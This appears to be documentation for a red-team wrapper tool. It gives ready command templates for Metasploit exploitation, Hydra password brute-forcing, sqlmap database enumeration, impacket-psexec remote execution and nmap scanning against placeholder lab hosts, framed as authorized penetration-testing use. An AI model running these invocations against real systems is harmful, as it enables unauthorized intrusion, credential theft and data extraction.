# Offensive tool templates for `exetool`

`exetool` (L5) invokes an external tool **you have installed**, fully
configured via `-tool` and `-toolargs` (comma-separated). Everything runs under
the RoE gate and is for **lab / authorized targets only**.

## Metasploit
```
redsquad.exe -target LAB_HOST -kind network -tool msfconsole -toolargs "-q,-x,resource templates/msf_exploit.rc" -maxlevel 5
```
Edit `templates/msf_exploit.rc` and fill `TARGET_HOST` / `TARGET_PORT`.

## Hydra (credential brute — authorized lab only)
```
redsquad.exe -target LAB_HOST -kind network -tool hydra -toolargs "-l,admin,-P,wordlist.txt,LAB_HOST,-t,4" -maxlevel 5
```

## SQLMap (against a lab web endpoint you own)
```
redsquad.exe -target http://LAB_HOST/PAGE -kind web -tool sqlmap -toolargs "-u,http://LAB_HOST/PAGE,--batch,--dbs" -maxlevel 5
```

## Impacket (authorized AD lab)
```
redsquad.exe -target LAB_DC -kind service -tool impacket-psexec -toolargs "DOMAIN/User:Pass@LAB_DC" -maxlevel 5
```

## Nmap (deeper scan than the built-in portscan)
```
redsquad.exe -target LAB_HOST -kind network -tool nmap -toolargs "-sV,-p-,LAB_HOST" -maxlevel 2
```

## Notes
- `-toolargs` must include the full command arguments, including the target.
- Keep `-maxlevel 5` so active tools run; the engine never exceeds the target's
  authorization severity cap.
- Add your own templates here as `.rc` / documented invocations.
